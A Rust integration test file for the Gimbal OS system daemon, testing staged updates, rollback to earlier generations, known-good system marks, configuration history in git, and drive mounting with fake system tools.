    assert_eq!(apps.deb("zoom").unwrap().version, "2.0");
    assert_eq!(
        apps.deb("zoom").unwrap().url.as_deref(),
        Some("https://zoom.us/zoom.deb")
    );
    assert_eq!(apps.deb("badapp").unwrap().version, "1.0");
    assert_eq!(apps.appimage("notes").unwrap().version, "1.1");
    assert_ne!(s.root("zoom").unwrap(), zoom_1, "the root follows");
    assert!(staged(&s).is_empty() && s.root("staged-zoom").is_none());
    assert!(!s.dir.join("state/prepared/state.json").exists());
    let nothing = s.with(async |c| c.update(false, |_| {}).await.unwrap());
    assert!(
        nothing
            .message
            .starts_with("Gimbal OS is already up to date"),
        "{}",
        nothing.message
    );
}

#[test]
fn a_failed_update_now_puts_the_app_updates_back_and_new_gimbal_os_takes_them() {
    let s = updating("staged-fails");
    std::fs::write(s.dir.join("state/remote-rev"), NEW).unwrap();
    let deb = s.deb("zoom", "1.0", "amd64");
    assert!(
        s.with(async |c| c.install_deb(&deb, "", |_| {}).await.unwrap())
            .ok
    );
    let zoom_1 = s.root("zoom").unwrap();
    let files = vec![(
        s.deb("zoom", "2.0", "amd64"),
        "deb".to_string(),
        String::new(),
    )];
    assert!(
        s.with(async |c| c.stage_updates(&files, |_| {}).await.unwrap())
            .ok
    );
    let prep = s.with(async |c| c.prepare(|_| {}).await.unwrap());
    assert_eq!(
        prep.message,
        "Gimbal OS bbbbbbb is prepared, with updates for zoom for tests 2.0."
    );
    let calls = std::fs::read_to_string(s.dir.join("state/nix-calls")).unwrap();
    assert!(calls.contains("--override-input gimbal github:Kcanady21/gimbal-nix/bbbbbbb"));
    // The switch fails: the lock, apps.json and the root go back, and the
    // update stays ready.
    std::fs::write(s.dir.join("state/switch-fails"), "").unwrap();
    let failed = s.with(async |c| c.update(false, |_| {}).await.unwrap());
    assert!(!failed.ok);
    assert_eq!(locked_rev(&s), OLD);
    assert_eq!(s.apps().deb("zoom").unwrap().version, "1.0");
    assert_eq!(s.root("zoom").unwrap(), zoom_1);
    assert_eq!(staged(&s).ids(), ["zoom"]);
    std::fs::remove_file(s.dir.join("state/switch-fails")).unwrap();
    let up = s.with(async |c| c.update(false, |_| {}).await.unwrap());
    assert!(up.ok, "{}", up.message);
    assert!(
        up.message
            .starts_with("Gimbal OS is updated from aaaaaaa to bbbbbbb")
    );
    assert!(
        up.message.ends_with("Also updated: zoom for tests 2.0."),
        "{}",
        up.message
    );
    assert_eq!(s.apps().deb("zoom").unwrap().version, "2.0");
}

#[test]
fn an_update_the_prepare_never_built_isnt_installed() {
    let s = updating("staged-unprepared");
    let deb = s.deb("zoom", "1.0", "amd64");
    assert!(
        s.with(async |c| c.install_deb(&deb, "", |_| {}).await.unwrap())
            .ok
    );
    let files = vec![(
        s.deb("zoom", "2.0", "amd64"),
        "deb".to_string(),
        String::new(),
    )];
    assert!(
        s.with(async |c| c.stage_updates(&files, |_| {}).await.unwrap())
            .ok
    );
    // Update now before the night: Gimbal OS only; the app waits for a
    // prepare that tried it.
    let up = s.with(async |c| c.update(false, |_| {}).await.unwrap());
    assert!(up.ok, "{}", up.message);
    assert!(!up.message.contains("Also updated"), "{}", up.message);
    assert_eq!(s.apps().deb("zoom").unwrap().version, "1.0");
    assert_eq!(staged(&s).ids(), ["zoom"]);
    // Updating the app by its own Update makes the staged one stale.
    let newer = s.deb("zoom", "3.0", "amd64");
    assert!(
        s.with(async |c| c.install_deb(&newer, "", |_| {}).await.unwrap())
            .ok
    );
    std::fs::write(s.dir.join("state/remote-rev"), NEW).unwrap();
    let nothing = s.with(async |c| c.prepare(|_| {}).await.unwrap());
    assert_eq!(
        nothing.message,
        "Gimbal OS is up to date; there is nothing to prepare."
    );
    assert!(staged(&s).is_empty() && s.root("staged-zoom").is_none());
}

#[test]
fn a_prepare_steps_aside_for_the_user() {
    let s = updating("prepare-cancel");
    std::fs::write(s.dir.join("state/remote-rev"), NEW).unwrap();
    std::fs::write(s.dir.join("state/slow-build"), "").unwrap();
    let (prep, apply) = s.with(async |c| {
        let c = std::rc::Rc::new(c);
        let ctx = glib::MainContext::ref_thread_default();
        let prep = {
            let c = c.clone();
            ctx.spawn_local(async move { c.prepare(|_| {}).await })
        };
        glib::timeout_future(Duration::from_millis(700)).await;
        let apply = c.apply(|_| {}).await;
        (prep.await.unwrap(), apply)
    });
    let apply = apply.unwrap();
    assert!(apply.ok, "the user's job ran: {}", apply.message);
    let prep = prep.unwrap();
    assert!(!prep.ok);
    assert_eq!(
        prep.message,
        "Stopped: someone needed Gimbal. It prepares again tomorrow night."
    );
}

// H1: records, going back and the history.

impl Setup {
    fn profile(&self) -> PathBuf {
        self.dir.join("profiles/system")
    }

    fn generation(&self) -> u32 {
        gm_core::generations::current(&self.profile()).unwrap()
    }

    fn record(&self, n: u32) -> gm_core::generations::Record {
        gm_core::generations::records(&self.dir.join("state/generations"))
            .remove(&n)
            .unwrap_or_else(|| panic!("no record for {n}"))
    }

    fn config_file(&self, name: &str) -> Option<String> {
        std::fs::read_to_string(self.dir.join("config").join(name)).ok()
    }

    fn history(&self, args: &[&str]) -> String {
        let out = Command::new("git")
            .arg("--git-dir")
            .arg(self.dir.join("state/history.git"))
            .args(args)
            .output()
            .unwrap();
        assert!(
            out.status.success(),
            "{}",
            String::from_utf8_lossy(&out.stderr)
        );
        String::from_utf8_lossy(&out.stdout).into_owned()
    }
}

#[test]
fn jobs_record_their_generation_and_going_back_puts_the_files_back() {
    let s = Setup::with_profile("go-back");
    std::fs::write(s.dir.join("config/flake.lock"), lock(OLD, "nixold")).unwrap();
    assert_eq!(s.generation(), 1);
    // An install makes generation 2, recorded with its files and line.
    let o = s.with(async |c| {
        c.install_nixpkgs("localsend", "", gm_core::apps::Channel::Stable, |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    assert_eq!(s.generation(), 2);
    let r2 = s.record(2);
    assert_eq!(r2.what, vec![o.message.clone()]);
    assert!(r2.files_known);
    assert_eq!(r2.files, vec!["flake.lock", "apps.json"]);
    assert_eq!(r2.rev.as_deref(), Some(OLD));
    assert!(!r2.user.is_empty());
    let apps2 = s.config_file("apps.json").unwrap();
    // A second app: generation 3.
    let o = s.with(async |c| {
        c.install_nixpkgs("unrar", "", gm_core::apps::Channel::Stable, |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    assert_eq!(s.generation(), 3);
    // Apply with nothing changed: no new generation, nothing added.
    let o = s.with(async |c| c.apply(|_| {}).await.unwrap());
    assert!(o.ok);
    assert_eq!(s.generation(), 3);
    assert_eq!(s.record(3).what.len(), 1);
    // Going back to 2: a new generation 4 with 2's system, switched to,
    // and 2's apps.json back.
    let mut events = Vec::new();
    let o = s.with(async |c| c.go_back(2, |e| events.push(e)).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert!(
        o.message.starts_with("Went back to the system from "),
        "{}",
        o.message
    );
    assert!(
        o.message.contains("(after: Installed localsend"),
        "{}",
        o.message
    );
    assert!(!o.message.contains("Restart"), "same kernel: {}", o.message);
    assert_eq!(s.generation(), 4);
    let gens = gm_core::generations::list(&s.profile());
    assert_eq!(gens[3].system, gens[1].system);
    let switches = std::fs::read_to_string(s.dir.join("state/switches")).unwrap();
    assert!(switches.trim_end().ends_with("switch"), "{switches}");
    assert_eq!(s.config_file("apps.json").unwrap(), apps2);
    let r4 = s.record(4);
    assert_eq!(r4.back_to, Some(2));
    assert!(r4.files_known);
    assert!(r4.what[0].starts_with("Went back"));
    // The next rebuild builds 2's system again: nothing new.
    let o = s.with(async |c| c.apply(|_| {}).await.unwrap());
    assert!(o.ok);
    assert_eq!(s.generation(), 4);
    // Back to the one in use: refused; to one that's gone: refused.
    let o = s.with(async |c| c.go_back(4, |_| {}).await.unwrap());
    assert!(!o.ok);
    assert_eq!(o.message, "That system is already the one in use.");
    let o = s.with(async |c| c.go_back(77, |_| {}).await.unwrap());
    assert!(!o.ok);
    // Forward again to 3.
    let o = s.with(async |c| c.go_back(3, |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert!(s.config_file("apps.json").unwrap().contains("unrar"));
}

#[test]
fn a_failed_go_back_leaves_everything_as_it_was() {
    let s = Setup::with_profile("go-back-fails");
    let o = s.with(async |c| {
        c.install_nixpkgs("localsend", "", gm_core::apps::Channel::Stable, |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    let apps = s.config_file("apps.json");
    std::fs::write(s.dir.join("state/go-back-fails"), "").unwrap();
    let o = s.with(async |c| c.go_back(1, |_| {}).await.unwrap());
    assert!(!o.ok);
    assert!(
        o.message.starts_with("Going back didn't finish"),
        "{}",
        o.message
    );
    assert_eq!(s.generation(), 2);
    assert!(
        !s.dir.join("profiles/system-3-link").exists(),
        "the new generation went"
    );
    assert_eq!(s.config_file("apps.json"), apps);
    let switches = std::fs::read_to_string(s.dir.join("state/switches")).unwrap();
    assert!(
        switches.trim_end().ends_with("boot"),
        "the old system's boot entry: {switches}"
    );
    assert!(!s.dir.join("state/generations/3").exists());
}

#[test]
fn going_back_to_an_unrecorded_system_leaves_the_folder() {
    let s = Setup::with_profile("go-back-unrecorded");
    let o = s.with(async |c| {
        c.install_nixpkgs("localsend", "", gm_core::apps::Channel::Stable, |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    let apps = s.config_file("apps.json");
    // Generation 1 predates gimbald's records.
    let o = s.with(async |c| c.go_back(1, |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert!(o.message.contains("left as they were"), "{}", o.message);
    assert_eq!(s.config_file("apps.json"), apps);
    let r = s.record(3);
    assert!(!r.files_known);
    assert!(r.files.is_empty());
    assert_eq!(r.back_to, Some(1));
}

#[test]
fn a_go_back_across_kernels_asks_for_a_restart() {
    let s = Setup::with_profile("go-back-kernel");
    std::fs::write(s.dir.join("state/kernel"), "linux-2").unwrap();
    let o = s.with(async |c| c.apply(|_| {}).await.unwrap());
    assert!(o.ok);
    assert_eq!(s.generation(), 2);
    // Booted into 2 (restarted after the kernel change).
    let two = gm_core::generations::list(&s.profile())[1].system.clone();
    std::fs::remove_file(s.dir.join("booted")).unwrap();
    std::os::unix::fs::symlink(&two, s.dir.join("booted")).unwrap();
    let o = s.with(async |c| c.go_back(1, |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert!(
        o.message.contains("Restart to finish going back"),
        "{}",
        o.message
    );
}

#[test]
fn imports_stay_rooted_while_their_generation_exists() {
    let s = Setup::with_profile("go-back-roots");
    let deb = s.deb("hello", "1.0", "amd64");
    let o = s.with(async |c| c.install_deb(&deb, "", |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    let n = s.generation();
    let root = s.dir.join(format!("gcroots/generations/{n}/hello"));
    assert!(std::fs::read_link(&root).is_ok(), "rooted for going back");
    let o = s.with(async |c| c.remove("hello", |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert!(s.root("hello").is_none(), "the app's own root went");
    assert!(std::fs::read_link(&root).is_ok(), "the generation's stays");
    // Going back to n: the app's own root is back; going back past it
    // drops it again.
    let o = s.with(async |c| c.go_back(n, |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert!(s.root("hello").is_some(), "its own root is back");
    let o = s.with(async |c| c.go_back(1, |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert!(s.config_file("apps.json").is_some());
    let o = s.with(async |c| c.go_back(n + 1, |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert!(s.root("hello").is_none(), "not in that system");
    // The weekly cleanup removed generation n: its record and roots go at
    // the next job.
    std::fs::remove_file(s.dir.join(format!("profiles/system-{n}-link"))).unwrap();
    let o = s.with(async |c| c.apply(|_| {}).await.unwrap());
    assert!(o.ok);
    assert!(!s.dir.join(format!("state/generations/{n}")).exists());
    assert!(!s.dir.join(format!("gcroots/generations/{n}")).exists());
}

// M55: systems marked as known good.

impl Setup {
    fn marks(&self) -> Vec<u32> {
        gm_core::generations::marks(&self.profile())
            .iter()
            .map(|m| m.number)
            .collect()
    }

    fn mark(&self, n: u32, on: bool, instead: Option<u32>) -> gm_system::Outcome {
        self.with(async |c| c.set_known_good(n, on, instead, |_| {}).await.unwrap())
    }

    /// The weekly cleanup removed `system-N-link`.
    fn clean_up(&self, n: u32) {
        std::fs::remove_file(self.dir.join(format!("profiles/system-{n}-link"))).unwrap();
    }

    fn there(&self, path: &str) -> bool {
        std::fs::symlink_metadata(self.dir.join(path)).is_ok()
    }

    /// The calls of a system's `switch-to-configuration`.
    fn switches(&self) -> Vec<String> {
        std::fs::read_to_string(self.dir.join("state/switches"))
            .unwrap_or_default()
            .lines()
            .map(str::to_string)
            .collect()
    }
}

#[test]
fn a_marked_system_outlives_the_cleanup_with_its_settings_and_apps() {
    let s = Setup::with_profile("known-good");
    std::fs::write(s.dir.join("config/flake.lock"), lock(OLD, "nixold")).unwrap();
    let deb = s.deb("hello", "1.0", "amd64");
    let o = s.with(async |c| c.install_deb(&deb, "", |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert_eq!(s.generation(), 2);
    let apps2 = s.config_file("apps.json").unwrap();
    let system2 = gm_core::generations::list(&s.profile())[1].system.clone();
    let o = s.with(async |c| c.remove("hello", |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    let (rebuilds, record3) = (s.rebuild_count(), s.record(3));

    // Marked: a profile of its own; the menu written once, by the system in
    // use, and its entry in a group of its own.
    let menu = s.dir.join("limine.conf");
    let text = std::fs::read_to_string(&menu).unwrap();
    std::fs::write(
        &menu,
        text.replace(
            "\n# Gimbal OS boot entries end here",
            "/+Gimbal OS profile 'known-good-2'\n//Generation 1\ncomment: Gimbal OS (Linux 7.3.6), built on x\nprotocol: linux\n\n# Gimbal OS boot entries end here",
        ),
    )
    .unwrap();
    let o = s.mark(2, true, None);
    assert!(o.ok, "{}", o.message);
    assert!(
        o.message.starts_with("Marked the system from ") && o.message.ends_with(" as known good."),
        "{}",
        o.message
    );
    assert_eq!(s.marks(), vec![2]);
    let own = gm_core::generations::mark_profile(&s.profile(), 2);
    assert_eq!(std::fs::canonicalize(&own).unwrap(), system2);
    let switches = s.switches();
    assert_eq!(switches.len(), 1, "{switches:?}");
    let in_use = std::fs::canonicalize(s.profile()).unwrap();
    assert_eq!(
        switches[0],
        format!("{}/bin/switch-to-configuration boot", in_use.display())
    );
    let text = std::fs::read_to_string(&menu).unwrap();
    let (top, rest) = text.split_once("/+Known good systems\n").unwrap();
    assert!(top.contains("/Gimbal OS\ncomment: System "), "{top}");
    let (good, _) = rest.split_once("/+Earlier systems\n").unwrap();
    assert!(good.contains("comment: System 2 · Linux 7.3.6"), "{good}");
    // Nothing was rebuilt, and History has no change for it.
    assert_eq!(s.generation(), 3);
    assert_eq!(s.rebuild_count(), rebuilds);
    assert_eq!(s.record(3), record3);

    // The cleanup takes its link. The next job keeps its record, and a
    // gimbald from before marks would remove it.
    s.clean_up(2);
    let o = s.with(async |c| c.apply(|_| {}).await.unwrap());
    assert!(o.ok);
    assert!(s.there("state/generations/2/record.json"));
    assert!(s.there("gcroots/generations/2/hello"));
    std::fs::remove_dir_all(s.dir.join("state/generations/2")).unwrap();
    std::fs::remove_dir_all(s.dir.join("gcroots/generations/2")).unwrap();
    assert_eq!(s.record(2).generation, 2, "the mark's own copy");

    // Back to it, with its settings and its imported app's file.
    let o = s.with(async |c| c.go_back(2, |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert!(o.message.contains("(after: "), "{}", o.message);
    assert!(!o.message.contains("left as they were"), "{}", o.message);
    assert_eq!(s.generation(), 4);
    assert_eq!(std::fs::canonicalize(s.profile()).unwrap(), system2);
    assert_eq!(s.config_file("apps.json").unwrap(), apps2);
    assert!(s.root("hello").is_some(), "its own root is back");
    assert!(s.record(4).files_known);

    // 4 is the same system: marked already, and the mark can go through it.
    // It's still kept then, by 4.
    let o = s.mark(4, true, None);
    assert!(o.ok);
    assert!(
        o.message.ends_with("is already marked as known good."),
        "{}",
        o.message
    );
    assert_eq!(s.marks(), vec![2]);
    let o = s.mark(4, false, None);
    assert!(o.ok, "{}", o.message);
    assert!(
        o.message.starts_with("Removed the mark. The system from ")
            && o.message.ends_with(" is cleaned up like any other now."),
        "{}",
        o.message
    );
    assert!(s.marks().is_empty());
    for gone in [
        "profiles/system-profiles/known-good-2",
        "profiles/system-profiles/known-good-2-1-link",
        "state/known-good/2",
        "gcroots/known-good/2",
    ] {
        assert!(!s.there(gone), "{gone} is still there");
    }
    assert!(s.there("state/generations/4/record.json"));
}

#[test]
fn a_fourth_mark_takes_the_place_of_one() {
    let s = Setup::with_profile("known-good-four");
    s.more_generations(7);
    for n in [3, 2, 4] {
        let o = s.mark(n, true, None);
        assert!(o.ok, "{}", o.message);
    }
    // Refused, naming the oldest, and nothing written.
    let before = s.switches().len();
    for instead in [None, Some(7)] {
        let o = s.mark(6, true, instead);
        assert!(!o.ok);
        assert!(
            o.message
                .starts_with(gm_core::generations::MARKS_FULL_START),
            "{}",
            o.message
        );
    }
    assert_eq!(s.marks(), vec![2, 3, 4]);
    assert_eq!(s.switches().len(), before);
    // In the oldest's place: one job, the menu written once.
    let o = s.mark(6, true, Some(2));
    assert!(o.ok, "{}", o.message);
    assert!(
        o.message.contains(" no longer has its mark."),
        "{}",
        o.message
    );
    assert_eq!(s.marks(), vec![3, 4, 6]);
    assert_eq!(s.switches().len(), before + 1);
    assert!(s.numbers().contains(&2), "2 is still kept by itself");
    // Remove earlier systems leaves the marked ones: 1 is the booted one, 8
    // the one in use, 7 and 6 the newest besides.
    let o = s.with(async |c| c.remove_systems(3, |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert_eq!(s.numbers(), vec![1, 3, 4, 6, 7, 8]);
    assert!(o.message.starts_with("Removed 2 earlier systems."));
    // One that isn't there, and taking off a mark that isn't.
    let o = s.mark(77, true, None);
    assert!(!o.ok);
    assert_eq!(
        o.message,
        "That system is no longer kept, so it can't be marked."
    );
    let o = s.mark(7, false, None);
    assert!(o.ok);
    assert_eq!(o.message, "That system isn't marked as known good.");
    // Off while its link is there: kept like the others.
    let o = s.mark(3, false, None);
    assert!(
        o.message.ends_with(" is cleaned up like any other now."),
        "{}",
        o.message
    );
    assert!(s.numbers().contains(&3));
}

#[test]
fn a_boot_menu_that_cant_be_written_leaves_the_marks_as_they_were() {
    let s = Setup::with_profile("known-good-menu");
    s.more_generations(5);
    for n in [2, 3, 4] {
        assert!(s.mark(n, true, None).ok);
    }
    s.clean_up(2);
    let fails = s.dir.join("state/boot-menu-fails");
    std::fs::write(&fails, "").unwrap();
    // A new mark in the oldest's place, whose system only its mark keeps.
    let o = s.mark(5, true, Some(2));
    assert!(!o.ok);
    assert_eq!(
        o.message,
        "The boot menu couldn't be updated, so the system wasn't marked. The log is under Details."
    );
    assert_eq!(s.marks(), vec![2, 3, 4]);
    assert!(!s.there("state/known-good/5"));
    assert_eq!(s.record(2).generation, 2, "its date is still known");
    let o = s.mark(2, false, None);
    assert!(!o.ok);
    assert!(o.message.contains("so the mark stays"), "{}", o.message);
    assert_eq!(s.marks(), vec![2, 3, 4]);
    let kept = gm_core::generations::kept(&s.profile());
    assert!(kept[1].number == 2 && kept[1].system.exists());
    std::fs::remove_file(fails).unwrap();
    let o = s.mark(5, true, Some(2));
    assert!(o.ok, "{}", o.message);
    assert!(
        o.message.ends_with(" lost its mark and is no longer kept."),
        "{}",
        o.message
    );
    assert_eq!(s.marks(), vec![3, 4, 5]);
    // One that only its mark kept.
    s.clean_up(3);
    let o = s.mark(3, false, None);
    assert!(
        o.message
            .starts_with("Removed the mark. Only the mark kept the system from ")
            && o.message
                .ends_with(", so it's gone from History and the boot menu."),
        "{}",
        o.message
    );
    assert_eq!(
        gm_core::generations::kept(&s.profile())
            .iter()
            .map(|g| g.number)
            .collect::<Vec<_>>(),
        vec![1, 4, 5, 6]
    );
}

#[test]
fn a_marked_system_without_a_record_keeps_its_date() {
    let s = Setup::with_profile("known-good-date");
    let made = gm_core::generations::list(&s.profile())[0].time;
    let o = s.with(async |c| {
        c.install_nixpkgs("localsend", "", gm_core::apps::Channel::Stable, |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    let apps = s.config_file("apps.json");
    std::thread::sleep(std::time::Duration::from_millis(1100));
    assert!(s.mark(1, true, None).ok);
    s.clean_up(1);
    let r = s.record(1);
    assert_eq!(r.time, made, "when it was made, not when it was marked");
    assert!(r.what.is_empty() && !r.files_known);
    // As going back to any unrecorded system.
    let o = s.with(async |c| c.go_back(1, |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert!(o.message.contains("left as they were"), "{}", o.message);
    assert_eq!(s.config_file("apps.json"), apps);
}

#[test]
fn a_marked_system_in_use_keeps_its_newest_record() {
    let s = Setup::with_profile("known-good-in-use");
    let deb = s.deb("hello", "1.0", "amd64");
    let o = s.with(async |c| c.install_deb(&deb, "", |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert!(s.mark(2, true, None).ok);
    let copy = |name: &str| std::fs::read_to_string(s.dir.join("state/known-good/2").join(name));
    assert!(copy("apps-pinned.json").is_err());
    // Pinning rebuilds nothing: it adds to the record of the same system.
    let o = s.with(async |c| {
        c.set_pinned(&[("hello".into(), true)], |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    assert_eq!(s.generation(), 2);
    let own =
        |name: &str| std::fs::read_to_string(s.dir.join("state/generations/2").join(name)).unwrap();
    assert_eq!(s.record(2).what.len(), 2);
    for name in ["record.json", "apps-pinned.json", "apps.json"] {
        assert_eq!(copy(name).unwrap(), own(name), "{name}");
    }
}

#[test]
fn the_history_saves_hand_edits_then_each_change() {
    let s = Setup::with_profile("history");
    std::fs::write(s.dir.join("config/configuration.nix"), "{ }\n").unwrap();
    let o = s.with(async |c| c.set_history(true, |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert!(
        s.history(&["log", "--format=%s"])
            .contains("History turned on")
    );
    // A hand edit, then an install: two commits, in that order.
    std::fs::write(
        s.dir.join("config/configuration.nix"),
        "{ networking.hostName = \"x\"; }\n",
    )
    .unwrap();
    let o = s.with(async |c| {
        c.install_nixpkgs("localsend", "", gm_core::apps::Channel::Stable, |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    let log = s.history(&["log", "--format=%s"]);
    let subjects: Vec<&str> = log.lines().collect();
    assert_eq!(subjects[0], o.message);
    assert_eq!(subjects[1], "Changes made outside Gimbal Manager");
    assert_eq!(subjects[2], "History turned on");
    let head = s.history(&["rev-parse", "HEAD"]);
    assert_eq!(
        s.record(s.generation()).history.as_deref(),
        Some(head.trim())
    );
    assert!(s.history(&["show", "--stat", "HEAD"]).contains("apps.json"));
    // A failed install commits nothing.
    let broken = s.deb("broken", "1.0", "amd64");
    let o = s.with(async |c| c.install_deb(&broken, "", |_| {}).await.unwrap());
    assert!(!o.ok);
    assert_eq!(s.history(&["rev-list", "--count", "HEAD"]).trim(), "3");
    // The folder never gets a .git; result links aren't saved.
    assert!(!s.dir.join("config/.git").exists());
    // Off keeps it; deleting needs it off.
    let o = s.with(async |c| c.delete_history(|_| {}).await.unwrap());
    assert!(!o.ok);
    let o = s.with(async |c| c.set_history(false, |_| {}).await.unwrap());
    assert!(o.ok);
    assert_eq!(o.message, "History is off. What was saved is kept.");
    let o = s.with(async |c| {
        c.install_nixpkgs("unrar", "", gm_core::apps::Channel::Stable, |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok);
    assert_eq!(s.history(&["rev-list", "--count", "HEAD"]).trim(), "3");
    // On again continues it.
    let o = s.with(async |c| c.set_history(true, |_| {}).await.unwrap());
    assert!(o.ok);
    assert_eq!(s.history(&["rev-list", "--count", "HEAD"]).trim(), "4");
    let o = s.with(async |c| c.set_history(false, |_| {}).await.unwrap());
    assert!(o.ok);
    let o = s.with(async |c| c.delete_history(|_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert!(!s.dir.join("state/history.git").exists());
}

#[test]
fn without_a_profile_nothing_is_recorded() {
    let s = Setup::new("no-profile");
    let o = s.with(async |c| {
        c.install_nixpkgs("localsend", "", gm_core::apps::Channel::Stable, |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok);
    assert!(!s.dir.join("state/generations").exists());
    let o = s.with(async |c| c.go_back(1, |_| {}).await.unwrap());
    assert!(!o.ok);
}

// M3: drives mounted at start.

impl Setup {
    /// A connected drive: `/dev/disk/by-uuid/UUID` and blkid's answers.
    fn disk(&self, uuid: &str, fs: &str, label: &str) {
        std::fs::create_dir_all(self.dir.join("by-uuid")).unwrap();
        std::fs::write(self.dir.join("by-uuid").join(uuid), "").unwrap();
        let d = self.dir.join("state/disk");
        std::fs::create_dir_all(&d).unwrap();
        std::fs::write(d.join(format!("{uuid}.TYPE")), format!("{fs}\n")).unwrap();
        std::fs::write(d.join(format!("{uuid}.LABEL")), format!("{label}\n")).unwrap();
    }

    fn disk_state(&self, name: &str) -> PathBuf {
        self.dir.join("state/disk").join(name)
    }

    fn drives(&self) -> gm_core::drives::DrivesFile {
        gm_core::drives::DrivesFile::parse(self.config_file("drives.json").as_deref()).unwrap()
    }

    fn calls(&self) -> String {
        std::fs::read_to_string(self.disk_state("calls")).unwrap_or_default()
    }

    fn rebuild_count(&self) -> usize {
        std::fs::read_to_string(self.dir.join("state/rebuilds"))
            .unwrap_or_default()
            .matches("--- rebuild")
            .count()
    }
}

#[test]
fn a_drive_is_tried_then_saved_and_rebuilt() {
    let s = Setup::new("drive-add");
    s.disk("AAAA-1111", "ntfs", "Games");
    let o = s.with(async |c| {
        c.add_drive("AAAA-1111", "/mnt/Games", false, "", |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    assert_eq!(
        o.message,
        "Games is at /mnt/Games, now and every time the computer starts."
    );
    let f = s.drives();
    let d = f.get("AAAA-1111").unwrap();
    assert_eq!(d.fs_type, "ntfs");
    assert_eq!(d.label, "Games");
    assert!(!d.encrypted);
    let me = std::fs::metadata(&s.dir)
        .map(|m| std::os::unix::fs::MetadataExt::uid(&m))
        .unwrap();
    assert_eq!(d.uid, me, "for the caller, from the bus");
    let calls = s.calls();
    assert!(calls.contains("fake-ntfs-probe --readwrite"), "{calls}");
    assert!(calls.contains("fake-mount -t ntfs3 -o ro"), "{calls}");
    assert!(calls.contains("fake-umount"), "{calls}");
    assert!(calls.contains("--mountpoint /mnt/Games"), "{calls}");
    assert_eq!(s.rebuild_count(), 1);
    // Removed: off the list, rebuilt.
    let o = s.with(async |c| c.remove_drive("AAAA-1111", |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert!(s.drives().drives.is_empty());
    assert_eq!(s.rebuild_count(), 2);
}

#[test]
fn a_failed_try_changes_nothing() {
    let s = Setup::new("drive-try-fails");
    s.disk("BBBB-2222", "ntfs", "Windows");
    std::fs::write(s.disk_state("ntfs-status"), "15").unwrap();
    let o = s.with(async |c| {
        c.add_drive("BBBB-2222", "/mnt/Windows", false, "", |_| {})
            .await
            .unwrap()
    });
    assert!(!o.ok);
    assert!(o.message.contains("Fast Startup"), "{}", o.message);
    assert!(s.config_file("drives.json").is_none());
    assert_eq!(s.rebuild_count(), 0);
    // A mount that fails, with its words.
    s.disk("CCCC-3333", "ext4", "Data");
    std::fs::write(s.disk_state("mount-fails"), "mount: /x: target is busy.\n").unwrap();
    let o = s.with(async |c| {
        c.add_drive("CCCC-3333", "/mnt/Data", false, "", |_| {})
            .await
            .unwrap()
    });
    assert!(!o.ok);
    assert!(o.message.contains("in use"), "{}", o.message);
    assert_eq!(s.rebuild_count(), 0);
    std::fs::remove_file(s.disk_state("mount-fails")).unwrap();
    // Refused before any try: not connected, a bad folder, a bad UUID, an
    // unsupported filesystem.
    for (uuid, at, words) in [
        ("DDDD-4444", "/mnt/X", "isn't connected"),
        ("CCCC-3333", "/etc/x", "Choose a folder"),
        ("../../x", "/mnt/X", "isn't a drive"),
    ] {
        let o = s.with(async |c| c.add_drive(uuid, at, false, "", |_| {}).await.unwrap());
        assert!(!o.ok);
        assert!(o.message.contains(words), "{uuid}: {}", o.message);
    }
    s.disk("EEEE-5555", "hfsplus", "Mac");
    let o = s.with(async |c| {
        c.add_drive("EEEE-5555", "/mnt/Mac", false, "", |_| {})
            .await
            .unwrap()
    });
    assert!(!o.ok);
    assert!(o.message.contains("doesn't mount hfsplus"), "{}", o.message);
    assert_eq!(s.rebuild_count(), 0);
}

#[test]
fn a_drive_that_wont_open_at_its_folder_is_set_back() {
    let s = Setup::new("drive-open-fails");
    s.disk("AAAA-1111", "exfat", "Stick");
    std::fs::write(s.disk_state("open-fails"), "").unwrap();
    let o = s.with(async |c| {
        c.add_drive("AAAA-1111", "/mnt/Stick", false, "", |_| {})
            .await
            .unwrap()
    });
    assert!(!o.ok);
    assert!(o.message.contains("set back"), "{}", o.message);
    assert!(s.config_file("drives.json").is_none(), "put back");
    assert_eq!(s.rebuild_count(), 2, "rebuilt again without it");
}

#[test]
fn an_encrypted_drive_needs_its_password_which_is_never_written() {
    let s = Setup::new("drive-luks");
    s.disk("5f3c2a10-1111-2222-3333-444455556666", "crypto_LUKS", "");
    std::fs::write(
        s.disk_state("5f3c2a10-1111-2222-3333-444455556666.inner.TYPE"),
        "ext4\n",
    )
    .unwrap();
    std::fs::write(
        s.disk_state("5f3c2a10-1111-2222-3333-444455556666.inner.LABEL"),
        "Vault\n",
    )
    .unwrap();
    let uuid = "5f3c2a10-1111-2222-3333-444455556666";
    let o = s.with(async |c| {
        c.add_drive(uuid, "/mnt/Vault", false, "", |_| {})
            .await
            .unwrap()
    });
